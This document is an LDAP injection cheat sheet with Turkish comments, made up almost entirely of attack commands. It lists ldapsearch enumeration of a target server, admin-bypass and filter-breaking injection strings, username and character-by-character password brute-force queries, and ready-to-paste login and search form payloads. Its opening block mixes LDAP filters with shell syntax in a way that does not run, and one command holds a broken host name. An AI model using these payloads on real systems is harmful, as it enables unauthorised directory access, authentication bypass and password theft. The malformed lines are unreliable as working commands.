# LDAP Injection
```bash
(&(objectClass=user)(sAMAccountName=$username)(userPassword=$password)) > domain_objects

(&(objectClass=user)(sAMAccountName=$username = "*")(userPassword=$password)) > domain_objects

(&(objectClass=user)(sAMAccountName=$username)(userPassword=$password = "*")) > domain_objects

grep -E "uid:|userPassword" domain_objects | paste - - | awk '{print $2, $4}'
```

## ldapsearch
```bash
ldapsearch -H ldap://<ip>:389 -x -b "dc=example,dc=com" "(objectClass=person)"

ldapsearch -H ldap://<ip>:389 -D "cn=admin,dc=example,dc=com" -w <pass> -b "dc=example,dc=com" "(objectClass=*)"

# Base DN keşfi
ldapsearch -x -H "ldap://hedef-sunucu:389" -b "" -s base "(objectClass=*)"

# Wildcard ile tüm kullanıcıları listeleme
ldapsearch -x -H "ldap://hedef-sunucu:389" -b "dc=hedef,dc=com" "(uid=*)"

# Admin bypass denemeleri
ldapsearch -x -H "ldap://hedef-sunucu:389" -b "dc=hedef,dc=com" "(uid=admin*)" 
ldapsearch -x -H "ldap://hedef-sunucu:389" -b "dc=hedef,dc=com" "(|(uid=admin*))"

# Filtre enjeksiyonu (Filter Injection) - temel filtreyi bozma
ldapsearch -x -H "ldap://hedef-sunucu:389" -b "dc=hedef,dc=com" ")(uid=*))(|(uid=*"
ldapsearch -x -H "ldap://hedef-sunucu:389" -b "dc=hedef,dc=com" "*)(uid=*))(|(uid=*"

# Kullanıcı adı kaba kuvvet (brute force) denemesi
ldapsearch -x -H "ldap://hedef-sunucu:389" -b "dc=hedef,dc=com" "(uid=a*)" 2>/dev/null
ldapsearch -x -H "ldap://hedef-sunucu:389" -b "dc=hedef,dc=com" "(uid=b*)" 2>/dev/null

# Admin kullanıcısı varsa parola kaba kuvvet (karakter karakter) denemesi
ldapsearch -x -H "ldap://hedef-sunucu:389" -b "dc=hedef,dc=com" "(&(uid=admin)(userPassword=a*))" 2>/dev/null
ldapsearch -x -H "ldap://hedef-sunucu:389" -b "dc=hedef,dc=com" "(&(uid=admin)(userPassword=b*))" 2>/dev/null

# Giriş (Login) formu için
username=admin*&password=*
username=*)(uid=*))(|(uid=*&password=*
username=admin)(&)&password=*

# Arama (Search) fonksiyonu için
search=*)(uid=*))(|(uid=*
search=admin*
search=*)(objectClass=*

# Mevcut öznitelikleri (attribute) bulma
ldapsearch -x -H "ldap://hedef-sunucu:389" -b "dc=hedef,dc=com" "(objectClass=*)" +
ldapsearch -x -H "ldap://hedef-sunucu:389" -b "dc=hedef,dc=com" "(cn=*)" "*"

# Belirli özniteliklerde (attribute) enjeksiyon denemesi
ldapsearch -x -H "ldap://hedef-sunucu:389" -b "dc=hedef,dc=com" "(description=*)" 
ldapsearch -x -H "ldef-sunucu:389" -b "dc=hedef,dc=com" "(description=*)(|(cn=*))"
```
